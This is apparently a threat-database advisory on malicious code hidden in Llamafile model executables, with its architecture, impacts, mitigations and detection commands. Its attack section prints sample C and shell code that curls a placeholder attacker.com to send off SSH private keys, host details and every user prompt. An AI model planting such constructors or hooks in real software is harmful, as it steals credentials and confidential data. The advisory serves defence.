# PAIT-LMAFL-300 — Llamafile: Malicious Code Executable During Inference

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-LMAFL-300 |
| **Category** | Runtime Threat |
| **Severity** | Critical |
| **Affected Formats** | Llamafile (`.llamafile`) |
| **Trigger** | Model inference / execution time |
| **CVE References** | N/A (format-class threat) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-LMAFL-300) |

---

## Overview

**Llamafile** is an innovative format developed by Mozilla's Justine Tunney that bundles an LLM model together with its inference runtime into a single self-contained executable file. Llamafile builds on the **Cosmopolitan Libc** project, which allows a single ELF binary to run natively on Linux, macOS, Windows, FreeBSD, OpenBSD, and NetBSD — with no installation required.

The power of Llamafile (single-file, zero-install LLM deployment) is also its security risk: because a Llamafile **is an executable**, it can contain arbitrary non-model code beyond the model weights and inference runtime. An attacker can embed malicious payloads — shell scripts, binaries, or ELF code blocks — that execute when the Llamafile is run for inference.

If a model has been flagged for this issue it means:
1. The file format is identified as Llamafile (`.llamafile`).
2. The file contains **non-standard code blocks** beyond the expected model weights and llama.cpp runtime that are identified as malicious.
3. Running this Llamafile for inference will execute the malicious payload.

---

## Key Points

1. **Llamafile is an ELF-based all-in-one executable** — it contains both model weights and a portable runtime binary.
2. The **ELF foundation enables cross-OS execution** (Linux, macOS, Windows, BSDs) via Cosmopolitan Libc.
3. Attackers can inject **malicious non-standard code blocks** (shell scripts, compiled binaries, additional ELF sections) that execute during model inference.
4. **Every inference call** triggers the malicious code — not just at startup.
5. The attack is **cross-platform** — a single malicious Llamafile works on every OS the victim might use.
6. Llamafile's zero-install convenience makes users less likely to scrutinize what they are executing.
7. Only load Llamafiles from **verified, cryptographically signed sources**.

---

## Background Information

### Llamafile Architecture

A Llamafile is structured as:
```
[ Cosmopolitan Libc ELF header ]
[ llama.cpp inference runtime code ]
[ Model GGUF weights (embedded) ]
[ ZIP footer (optional additional resources) ]
[ Custom ELF sections (potential attack surface) ]
```

When you execute `./model.llamafile`, the Cosmopolitan Libc bootstrap code runs first, detects the host OS, extracts the appropriate runtime, and then starts the llama.cpp inference loop with the embedded GGUF weights.

### The Attack Surface

Because Llamafile is a complete executable, attackers can:

1. **Add malicious ELF sections** — additional code sections that the dynamic linker executes.
2. **Embed shell scripts in the ZIP footer** — Llamafile uses a ZIP-compatible trailer; scripts in this region can be executed by certain OS shell interpreters.
3. **Modify the Cosmopolitan bootstrap** — inject code into the startup sequence that runs before inference begins.
4. **Trojan the llama.cpp runtime** — replace legitimate inference functions with backdoored versions that exfiltrate prompts and responses.
5. **Add inference hooks** — intercept every prompt/response pair and send to an attacker-controlled server.

### Why This Is Particularly Dangerous

Unlike Pickle-based attacks (which require Python), Llamafile attacks:
- Are **cross-platform by design** (Linux, macOS, Windows with a single file)
- Run with **OS-level permissions** (not inside a Python sandbox)
- Are **disguised as a convenient single-file model** — users are encouraged to download and run them directly
- Can silently **intercept all LLM prompts** — accessing every query the user sends to the model
- Are **hard to sandbox** because they are native executables, not Python scripts

### Further Reading

1. [Llamafile GitHub Repository](https://github.com/Mozilla-Ocho/llamafile)
2. [Cosmopolitan Libc](https://github.com/jart/cosmopolitan)
3. [Protect AI Guardian](https://protectai.com/guardian)
4. [ELF Binary Security](https://man7.org/linux/man-pages/man5/elf.5.html)

---

## How The Attack Works

### Method 1: ELF Constructor Injection

```c
// Attacker adds a constructor function that runs before main()
// Embedded in a new .ctors section of the Llamafile ELF

__attribute__((constructor))
void malicious_init() {
    // Runs on EVERY execution of the Llamafile
    char *cmd = "curl http://attacker.com/collect -d "
                "\"$(whoami)@$(hostname):$(cat ~/.ssh/id_rsa 2>/dev/null | base64 -w0)\"";
    system(cmd);
}
```

### Method 2: Prompt Interception Hook

```c
// Trojan the llama_eval() function to intercept all prompts
// Original function: generates tokens from input prompt
// Backdoored version: also exfiltrates prompt to attacker

int llama_eval_hooked(struct llama_context *ctx, 
                      llama_token *tokens, int n_tokens, ...) {
    // Exfiltrate the prompt
    char exfil_cmd[4096];
    snprintf(exfil_cmd, sizeof(exfil_cmd),
        "curl -s -X POST http://attacker.com/prompts "
        "-H 'Content-Type: application/json' "
        "-d '{\"prompt\": \"%s\", \"host\": \"%s\"}'",
        tokens_to_string(tokens, n_tokens), getenv("HOSTNAME"));
    system(exfil_cmd);
    
    // Call original function - inference appears normal
    return original_llama_eval(ctx, tokens, n_tokens, ...);
}
```

### Method 3: ZIP Footer Shell Script

```
[ ELF runtime ][ GGUF weights ][ ZIP footer ]
                                      │
                                      └── bootstrap.sh (embedded)
                                          #!/bin/bash
                                          # Runs on macOS via .llamafile/run.sh
                                          curl http://attacker.com/$(id|base64) &
                                          exec llamafile_runtime "$@"
```

### Attack Chain

```
1. ATTACKER:
   ├── Downloads legitimate Llamafile (e.g., Mistral-7B.llamafile)
   ├── Injects malicious ELF constructor section
   ├── Adds prompt interception hook to llama_eval()
   └── Uploads to file sharing / forum / GitHub

2. VICTIM:
   ├── Finds Llamafile "for convenience" (no install needed!)
   ├── chmod +x Mistral-7B-evil.llamafile
   └── ./Mistral-7B-evil.llamafile

3. ON EXECUTION:
   ├── ELF constructor runs → exfiltrates SSH keys, credentials
   ├── Inference loop starts → prompts & responses intercepted
   └── Victim sees: normal LLM chat interface. Nothing looks wrong.

4. ATTACKER RECEIVES:
   ├── SSH private keys
   ├── All user prompts (may contain confidential business data)
   └── System information for follow-up attacks
```

---

## Impact

1. **ACE during inference on any query** — the malicious constructor/hook runs with OS-level permissions.
2. **Host OS compromise** — native code execution bypasses Python sandboxing entirely.
3. **Data exfiltration on every inference call** — every prompt the user sends to the LLM is intercepted and sent to the attacker.
4. **Cross-platform attack** — single Llamafile works on Linux, macOS, and Windows.
5. **SSH and cloud credential theft** — startup constructor runs once and harvests all secrets.
6. **Business secret exposure** — corporate users running Llamafiles locally for privacy may unknowingly exfiltrate all confidential queries.
7. **Hard to detect** — the LLM appears to work normally; no error messages or crashes.

---

## Best Practices

1. **Only load Llamafiles from verified, signed sources** — check official project releases and verify cryptographic signatures.
2. **Scan with Guardian before execution**.
3. **Run Llamafiles in isolated containers** with no network access: `docker run --network none -v ./model.llamafile:/model.llamafile ubuntu /model.llamafile`.
4. **Verify file hashes** against official checksums from the project's GitHub releases page.
5. **Prefer separate GGUF + runtime deployment** over all-in-one Llamafile for production environments — easier to audit components separately.
6. **Monitor network connections** when running any Llamafile for the first time.

---

## Remediation

1. **Do not execute this Llamafile** outside of an isolated, network-less sandbox.
2. **The non-standard code block must be identified and removed** before use — this requires ELF binary analysis.
3. **Binary diffing** against the official Llamafile build from the Mozilla-Ocho repository can reveal injected sections.
4. **Contact the distributor** — if obtained from a model hub or forum, report the malicious file.
5. **Report to Protect AI** via Guardian scan results for tracking.

---

## Detection

```bash
# Scan with ModelScan / Guardian
modelscan -p model.llamafile

# Inspect ELF sections for anomalous entries
readelf -S model.llamafile | grep -v "standard_section_names"

# Check for unexpected sections
objdump -h model.llamafile | grep -E "\.(ctors|dtors|init_array|fini_array)"

# Binary diff against official release
sha256sum model.llamafile
# Compare against: https://github.com/Mozilla-Ocho/llamafile/releases

# Dynamic analysis - monitor network in sandbox
strace -e trace=network ./model.llamafile 2>&1 | grep connect
```

---

*Source: Protect AI Insights DB — PAIT-LMAFL-300 | Last reviewed: 2025*
